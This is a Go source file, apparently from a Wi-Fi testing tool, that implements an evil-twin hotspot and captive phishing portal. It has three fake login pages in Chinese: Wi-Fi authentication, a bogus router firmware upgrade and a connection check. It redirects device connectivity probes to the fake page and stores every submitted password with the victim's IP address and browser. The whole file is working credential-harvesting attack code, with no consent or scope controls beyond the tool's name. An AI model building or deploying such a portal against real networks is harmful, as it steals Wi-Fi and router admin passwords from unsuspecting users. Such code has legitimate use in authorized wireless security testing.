package wifi

import (
	"context"
	"fmt"
	"html"
	"net"
	"net/http"
	"sort"
	"strings"
	"sync"
	"time"

	"github.com/addxemmm/wifi-test-tool/internal/config"
)

// PhishingTemplate describes one built-in captive portal page.
type PhishingTemplate struct {
	ID          string `json:"id"`
	Name        string `json:"name"`
	Description string `json:"description"`
	Field       string `json:"field"`
}

// PhishingTemplates lists the built-in portal pages.
var PhishingTemplates = []PhishingTemplate{
	{ID: "wifi-auth", Name: "Wi-Fi 认证", Description: "要求输入当前 Wi-Fi 密码以完成认证（常见于酒店/商场热点）。", Field: "password"},
	{ID: "firmware-upgrade", Name: "路由器固件升级", Description: "伪装成路由器固件升级页面，诱导输入管理员密码。", Field: "admin_password"},
	{ID: "wifi-connect", Name: "网络连接验证", Description: "提示网络连接异常，要求重新输入 Wi-Fi 密码。", Field: "wifi_password"},
}

// PhishingRequest configures a captive portal hotspot.
type PhishingRequest struct {
	Interface string `json:"interface"`
	SSID      string `json:"ssid"`
	Channel   int    `json:"channel"`
	Band      string `json:"band"`
	Template  string `json:"template"`
	Title     string `json:"title,omitempty"`
	Force     bool   `json:"force,omitempty"`
}

// PhishingConfigPublic is the sanitized portal configuration.
type PhishingConfigPublic struct {
	Interface string `json:"interface"`
	SSID      string `json:"ssid"`
	Channel   int    `json:"channel"`
	Band      string `json:"band"`
	Template  string `json:"template"`
	Title     string `json:"title"`
	PortalURL string `json:"portal_url"`
}

// Submission is one captured credential form POST.
type Submission struct {
	ID        int               `json:"id"`
	Time      time.Time         `json:"time"`
	ClientIP  string            `json:"client_ip"`
	UserAgent string            `json:"user_agent"`
	Fields    map[string]string `json:"fields"`
}

// PhishingStatus is the observable portal state.
type PhishingStatus struct {
	Running     bool                  `json:"running"`
	State       string                `json:"state"`
	Config      *PhishingConfigPublic `json:"config,omitempty"`
	PortalURL   string                `json:"portal_url,omitempty"`
	StartedAt   *time.Time            `json:"started_at,omitempty"`
	Clients     []Client              `json:"clients"`
	Submissions []Submission          `json:"submissions"`
	Error       string                `json:"error,omitempty"`
}

// PortalManager runs the evil-twin hotspot and captive portal HTTP server.
type PortalManager struct {
	ap     *APManager
	cfg    config.Config
	mu     sync.Mutex
	active bool
	errMsg string
	req    *PhishingRequest
	srv    *http.Server
	ln     net.Listener
	url    string
	at     time.Time
	subs   []Submission
	seq    int
}

// IsActive reports whether this manager owns the currently running hotspot
// and portal server. If the underlying AP exited it reconciles ownership and
// closes the portal server.
func (p *PortalManager) IsActive() bool {
	p.mu.Lock()
	active := p.active
	if active && !p.ap.IsRunning() {
		p.active = false
		p.errMsg = "hotspot session ended"
		srv, ln := p.srv, p.ln
		p.srv, p.ln = nil, nil
		p.mu.Unlock()
		if srv != nil {
			_ = srv.Close()
		}
		if ln != nil {
			_ = ln.Close()
		}
		return false
	}
	p.mu.Unlock()
	return active
}

// NewPortalManager creates a portal manager sharing the AP engine.
func NewPortalManager(ap *APManager, cfg config.Config) *PortalManager {
	return &PortalManager{ap: ap, cfg: cfg}
}

func templateByID(id string) (PhishingTemplate, bool) {
	for _, t := range PhishingTemplates {
		if t.ID == id {
			return t, true
		}
	}
	return PhishingTemplate{}, false
}

// Start launches the hotspot and captive portal.
func (p *PortalManager) Start(ctx context.Context, req PhishingRequest) (PhishingStatus, error) {
	tpl, ok := templateByID(req.Template)
	if !ok {
		return PhishingStatus{}, &ValidationError{Field: "template", Message: "unknown portal template"}
	}
	if err := ValidateInterfaceName(req.Interface); err != nil {
		return PhishingStatus{}, err
	}
	if err := ValidateSSID(req.SSID); err != nil {
		return PhishingStatus{}, err
	}
	title := strings.TrimSpace(req.Title)
	if title == "" {
		title = tpl.Name
	}
	if len(title) > 80 || ssidBadRe.MatchString(title) {
		return PhishingStatus{}, &ValidationError{Field: "title", Message: "title must be at most 80 characters without control characters"}
	}
	band, channel, _, err := NormalizeAPBandChannel(req.Band, req.Channel)
	if err != nil {
		return PhishingStatus{}, err
	}
	req.Band, req.Channel = band, channel

	p.mu.Lock()
	if p.ap.IsRunning() && !p.active {
		p.mu.Unlock()
		return PhishingStatus{}, &ConflictError{Message: "a normal hotspot is already running; stop it before starting phishing mode"}
	}
	wasActive := p.active
	var oldSrv *http.Server
	if wasActive {
		oldSrv = p.srv
		p.srv = nil
		p.ln = nil
		p.active = false
	}
	p.mu.Unlock()

	if wasActive {
		if oldSrv != nil {
			shutdownCtx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
			_ = oldSrv.Shutdown(shutdownCtx)
			cancel()
		}
		p.ap.Stop(context.Background())
	}

	_, err = p.ap.StartCaptive(ctx, APConfig{
		Interface: req.Interface,
		SSID:      req.SSID,
		Channel:   channel,
		Band:      band,
		Force:     req.Force,
	})
	if err != nil {
		return PhishingStatus{}, err
	}
	port := p.cfg.PortalPort
	if port <= 0 {
		port = 80
	}
	addr := net.JoinHostPort(p.cfg.APNet.IP, fmt.Sprintf("%d", port))
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		p.ap.Stop(context.Background())
		return PhishingStatus{}, &ConflictError{Message: fmt.Sprintf("cannot bind portal HTTP server on %s: %v (port %d may be in use)", addr, err, port)}
	}
	portalURL := "http://" + p.cfg.APNet.IP
	if port != 80 {
		portalURL += fmt.Sprintf(":%d", port)
	}
	handler := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		p.servePortal(w, r, req, title, portalURL)
	})
	srv := &http.Server{
		Handler:           handler,
		ReadHeaderTimeout: 10 * time.Second,
		ReadTimeout:       15 * time.Second,
		WriteTimeout:      15 * time.Second,
		IdleTimeout:       60 * time.Second,
	}
	p.mu.Lock()
	p.req = &req
	p.srv = srv
	p.ln = ln
	p.url = portalURL
	p.at = time.Now()
	p.subs = nil
	p.seq = 0
	p.active = true
	p.errMsg = ""
	p.mu.Unlock()
	go func() {
		_ = srv.Serve(ln)
	}()
	return p.status(ctx), nil
}

// Stop shuts down the portal and hotspot it owns. A normal AP started outside
// phishing mode is never stopped.
func (p *PortalManager) Stop(ctx context.Context) PhishingStatus {
	p.mu.Lock()
	srv := p.srv
	p.srv = nil
	p.ln = nil
	wasActive := p.active
	p.active = false
	p.errMsg = ""
	p.mu.Unlock()
	if srv != nil {
		shutdownCtx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
		_ = srv.Shutdown(shutdownCtx)
		cancel()
	}
	if wasActive {
		p.ap.Stop(context.Background())
	}
	return p.status(ctx)
}

// Shutdown stops the portal permanently.
func (p *PortalManager) Shutdown(ctx context.Context) {
	p.mu.Lock()
	srv := p.srv
	p.srv = nil
	p.ln = nil
	wasActive := p.active
	p.active = false
	p.errMsg = ""
	p.mu.Unlock()
	if srv != nil {
		shutdownCtx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
		_ = srv.Shutdown(shutdownCtx)
		cancel()
	}
	if wasActive {
		stopCtx := ctx
		if stopCtx == nil {
			stopCtx = context.Background()
		}
		p.ap.Stop(stopCtx)
	}
}

// Status returns the portal state, clients and submissions. The AP status
// query runs without holding p.mu so a slow hostapd_cli call cannot block
// portal operations.
func (p *PortalManager) Status(ctx context.Context) PhishingStatus {
	return p.status(ctx)
}

func (p *PortalManager) status(ctx context.Context) PhishingStatus {
	if ctx == nil {
		ctx = context.Background()
	}
	p.mu.Lock()
	st, needAP, srvAt := p.snapshotLocked()
	p.mu.Unlock()
	if !needAP {
		return st
	}
	apStatus := p.ap.Status(ctx)
	if apStatus.Running {
		st.Running = true
		st.State = "running"
		st.Clients = apStatus.Clients
		return st
	}
	errMsg := apStatus.Error
	if errMsg == "" {
		errMsg = "hotspot session ended"
	}
	p.mu.Lock()
	defer p.mu.Unlock()
	if p.srv != srvAt || p.srv == nil {
		// Portal was stopped or restarted while the AP status was queried.
		st.Running = false
		st.State = "stopped"
		st.Error = ""
		if p.errMsg != "" {
			st.State = "error"
			st.Error = p.errMsg
		}
		return st
	}
	// The underlying hotspot exited: release ownership and close the portal
	// server so no listener is left behind.
	p.active = false
	p.errMsg = errMsg
	srv, ln := p.srv, p.ln
	p.srv, p.ln = nil, nil
	if srv != nil {
		_ = srv.Close()
	}
	if ln != nil {
		_ = ln.Close()
	}
	st.Running = false
	st.State = "error"
	st.Error = errMsg
	return st
}

// snapshotLocked builds the status payload without querying the AP. Caller
// must hold p.mu. needAP reports whether the caller should query ap.Status
// after unlocking.
func (p *PortalManager) snapshotLocked() (st PhishingStatus, needAP bool, srvAt *http.Server) {
	st = PhishingStatus{State: "stopped", Clients: []Client{}, Submissions: []Submission{}}
	if p.req == nil {
		return st, false, nil
	}
	url := p.url
	st.Config = &PhishingConfigPublic{
		Interface: p.req.Interface,
		SSID:      p.req.SSID,
		Channel:   p.req.Channel,
		Band:      p.req.Band,
		Template:  p.req.Template,
		Title:     p.runningTitle(),
		PortalURL: url,
	}
	st.PortalURL = url
	at := p.at
	st.StartedAt = &at
	subs := make([]Submission, len(p.subs))
	copy(subs, p.subs)
	sort.SliceStable(subs, func(i, j int) bool { return subs[i].ID < subs[j].ID })
	st.Submissions = subs
	if p.srv == nil {
		if p.errMsg != "" {
			st.State = "error"
			st.Error = p.errMsg
		}
		return st, false, nil
	}
	return st, true, p.srv
}

func (p *PortalManager) runningTitle() string {
	tpl, _ := templateByID(p.req.Template)
	if strings.TrimSpace(p.req.Title) != "" {
		return strings.TrimSpace(p.req.Title)
	}
	return tpl.Name
}

var captiveProbePaths = map[string]bool{
	"/generate_204": true, "/gen_204": true, "/hotspot-detect.html": true,
	"/library/test/success.html": true, "/connecttest.txt": true, "/ncsi.txt": true,
	"/success.txt": true, "/kindle-wifi/wifistub.html": true, "/redirect": true,
	"/canonical.html": true,
}

func (p *PortalManager) servePortal(w http.ResponseWriter, r *http.Request, req PhishingRequest, title, portalURL string) {
	w.Header().Set("Cache-Control", "no-store")
	w.Header().Set("X-Content-Type-Options", "nosniff")
	path := r.URL.Path
	if r.Method == http.MethodPost && path == "/submit" {
		p.handleSubmit(w, r, req)
		return
	}
	if r.Method != http.MethodGet && r.Method != http.MethodHead {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	switch {
	case path == "/favicon.ico":
		w.WriteHeader(http.StatusNoContent)
	case captiveProbePaths[path]:
		http.Redirect(w, r, portalURL+"/", http.StatusFound)
	case path == "/success":
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		_, _ = w.Write([]byte(renderPortalSuccess(req.SSID)))
	case path == "/" || path == "/index.html" || path == "/portal":
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		_, _ = w.Write([]byte(RenderPortalPage(req.Template, req.SSID, title)))
	default:
		// Captive DNS resolves every name here; serve the portal for any path.
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		_, _ = w.Write([]byte(RenderPortalPage(req.Template, req.SSID, title)))
	}
}

func (p *PortalManager) handleSubmit(w http.ResponseWriter, r *http.Request, req PhishingRequest) {
	r.Body = http.MaxBytesReader(w, r.Body, 16<<10)
	if err := r.ParseForm(); err != nil {
		http.Error(w, "bad request", http.StatusBadRequest)
		return
	}
	fields := map[string]string{}
	for k, vals := range r.PostForm {
		if k == "template" || len(vals) == 0 {
			continue
		}
		if len(k) > 64 {
			continue
		}
		v := vals[0]
		if len(v) > 256 {
			v = v[:256]
		}
		fields[k] = v
	}
	if len(fields) == 0 {
		http.Error(w, "no fields submitted", http.StatusBadRequest)
		return
	}
	ip := r.RemoteAddr
	if host, _, err := net.SplitHostPort(ip); err == nil {
		ip = host
	}
	p.mu.Lock()
	p.seq++
	sub := Submission{
		ID:        p.seq,
		Time:      time.Now(),
		ClientIP:  ip,
		UserAgent: truncate(r.UserAgent(), 200),
		Fields:    fields,
	}
	p.subs = append(p.subs, sub)
	if len(p.subs) > 200 {
		p.subs = p.subs[len(p.subs)-200:]
	}
	p.mu.Unlock()
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	_, _ = w.Write([]byte(renderPortalSuccess(req.SSID)))
}

func truncate(s string, max int) string {
	if len(s) <= max {
		return s
	}
	return s[:max]
}

// RenderPortalPage renders a self-contained captive portal page for a template.
func RenderPortalPage(templateID, ssid, title string) string {
	escSSID := html.EscapeString(ssid)
	heading, subtitle, fieldLabel, placeholder, button := "Wi-Fi 认证", "请输入 Wi-Fi 密码以连接网络", "Wi-Fi 密码", "请输入密码", "连接"
	switch templateID {
	case "firmware-upgrade":
		heading = "路由器固件升级"
		subtitle = "检测到路由器固件需要更新，请输入管理员密码以继续。"
		fieldLabel = "管理员密码"
		placeholder = "请输入管理员密码"
		button = "开始升级"
	case "wifi-connect":
		heading = "网络连接"
		subtitle = "网络连接异常，请重新输入 Wi-Fi 密码以完成认证。"
		fieldLabel = "Wi-Fi 密码"
		placeholder = "请输入 Wi-Fi 密码"
		button = "重新连接"
	}
	if t := strings.TrimSpace(title); t != "" {
		heading = t
	}
	escHeading := html.EscapeString(heading)
	field := "password"
	if tpl, ok := templateByID(templateID); ok {
		field = tpl.Field
	}
	return `<!doctype html>
<html lang="zh-CN"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>` + escHeading + `</title>
<style>
*{box-sizing:border-box}
body{margin:0;min-height:100vh;display:grid;place-items:center;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI","PingFang SC","Microsoft YaHei",sans-serif;background:linear-gradient(160deg,#0b1f33 0%,#12304a 55%,#0e3a33 100%);color:#12283a;padding:24px}
.card{width:min(420px,100%);background:#fff;border-radius:22px;padding:34px 30px;box-shadow:0 30px 70px rgba(0,0,0,.35)}
.badge{display:inline-flex;align-items:center;gap:7px;color:#0c8a67;background:#e8f9f3;border:1px solid #b5ead9;border-radius:999px;padding:5px 10px;font-size:12px;font-weight:700}
.badge i{width:7px;height:7px;border-radius:50%;background:#12a77d;display:block}
h1{font-size:23px;margin:18px 0 8px;letter-spacing:-.02em}
p.sub{margin:0 0 24px;color:#607484;font-size:14px;line-height:1.6}
.ssid{background:#f4f8f7;border:1px solid #dce7e4;border-radius:11px;padding:11px 14px;font-size:13px;color:#3d5566;margin-bottom:18px}
.ssid b{color:#12283a}
label{display:block;font-size:12px;font-weight:700;margin-bottom:7px}
input[type=password],input[type=text]{width:100%;height:46px;border:1px solid #c6d6d1;border-radius:11px;padding:0 13px;font-size:15px;outline:none}
input:focus{border-color:#20c997;box-shadow:0 0 0 3px rgba(32,201,151,.25)}
button{width:100%;height:46px;margin-top:16px;border:0;border-radius:11px;background:#20c997;color:#05261d;font-size:15px;font-weight:800;cursor:pointer}
.foot{margin-top:18px;color:#8998a4;font-size:11px;text-align:center;line-height:1.6}
</style></head><body>
<div class="card">
  <span class="badge"><i></i>安全认证</span>
  <h1>` + escHeading + `</h1>
  <p class="sub">` + subtitle + `</p>
  <div class="ssid">当前网络：<b>` + escSSID + `</b></div>
  <form method="post" action="/submit" autocomplete="off">
    <input type="hidden" name="template" value="` + html.EscapeString(templateID) + `">
    <label for="f">` + fieldLabel + `</label>
    <input id="f" name="` + html.EscapeString(field) + `" type="password" placeholder="` + placeholder + `" required>
    <button type="submit">` + button + `</button>
  </form>
  <p class="foot">连接后即可正常访问网络。请妥善保管您的凭证。</p>
</div>
</body></html>`
}

func renderPortalSuccess(ssid string) string {
	escSSID := html.EscapeString(ssid)
	return `<!doctype html>
<html lang="zh-CN"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>连接成功</title>
<style>
body{margin:0;min-height:100vh;display:grid;place-items:center;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI","PingFang SC","Microsoft YaHei",sans-serif;background:linear-gradient(160deg,#0b1f33,#0e3a33);color:#12283a;padding:24px}
.card{width:min(400px,100%);background:#fff;border-radius:22px;padding:36px 30px;text-align:center;box-shadow:0 30px 70px rgba(0,0,0,.35)}
.dot{width:58px;height:58px;margin:0 auto 18px;border-radius:50%;display:grid;place-items:center;background:#e8f9f3;color:#0c8a67;font-size:28px;font-weight:900}
h1{font-size:22px;margin:0 0 9px}
p{margin:0;color:#607484;font-size:14px;line-height:1.65}
</style></head><body>
<div class="card"><div class="dot">✓</div><h1>连接成功</h1><p>已加入网络 <b>` + escSSID + `</b>，正在验证网络连通性…</p></div>
</body></html>`
}
